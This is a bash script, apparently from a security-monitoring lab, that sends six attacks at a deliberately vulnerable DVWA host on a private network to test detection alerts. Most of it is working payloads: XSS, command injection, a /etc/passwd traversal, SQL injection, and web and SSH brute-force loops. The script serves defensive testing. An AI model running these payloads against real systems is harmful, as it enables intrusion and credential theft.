#!/usr/bin/env bash
# combined_test.sh
# Purpose: run all six lab attacks in one sequence.
# Requirements: run on Kali. DVWA_SESSION must hold a current DVWA PHPSESSID.
# Usage:  export DVWA_SESSION='<SESSION>'
#         ./combined_test.sh
set -u

: "${DVWA_SESSION:?Set DVWA_SESSION first: export DVWA_SESSION='<SESSION>'}"

DVWA="http://192.168.50.20/DVWA"
COOKIE="PHPSESSID=${DVWA_SESSION}; security=low"
ANALYST="192.168.50.10"
ATTACKER="192.168.50.40"

echo "[1/6] Reflected XSS (100021) from analyst"
curl -s -o /dev/null --interface "$ANALYST" -G "$DVWA/vulnerabilities/xss_r/" \
  --data-urlencode 'name=<script>alert(1)</script>' -b "$COOKIE"

echo "[2/6] Command injection (100022) from analyst"
curl -s -o /dev/null --interface "$ANALYST" -G "$DVWA/vulnerabilities/exec/" \
  --data-urlencode 'ip=127.0.0.1; id' --data-urlencode 'Submit=Submit' -b "$COOKIE"

echo "[3/6] File inclusion (100023) from analyst"
curl -s -o /dev/null --interface "$ANALYST" -G "$DVWA/vulnerabilities/fi/" \
  --data-urlencode 'page=../../../../etc/passwd' -b "$COOKIE"

echo "[4/6] SQL injection (100020) from analyst (allowlisted, not blocked)"
curl -s -o /dev/null --interface "$ANALYST" -G "$DVWA/vulnerabilities/sqli/" \
  --data-urlencode "id=1' OR '1'='1" --data-urlencode 'Submit=Submit' -b "$COOKIE"

echo "[5/6] Web brute force burst (100024) from analyst"
for i in 1 2 3 4 5; do
  curl -s -o /dev/null --interface "$ANALYST" -G "$DVWA/vulnerabilities/brute/" \
    --data-urlencode "username=admin" --data-urlencode "password=wrong$i" \
    --data-urlencode "Login=Login" -b "$COOKIE"
done

echo "[6/6] SSH brute force (100010) from attacker, triggers block"
for i in 1 2 3 4 5; do
  timeout 8 ssh -b "$ATTACKER" -o BatchMode=yes -o ConnectTimeout=3 \
    -o StrictHostKeyChecking=no wronguser@192.168.50.20 2>/dev/null
done

echo "Done. Wait about 60 s, then check the dashboard, Jira, and Telegram."
echo "Then run ./verify_block.sh"
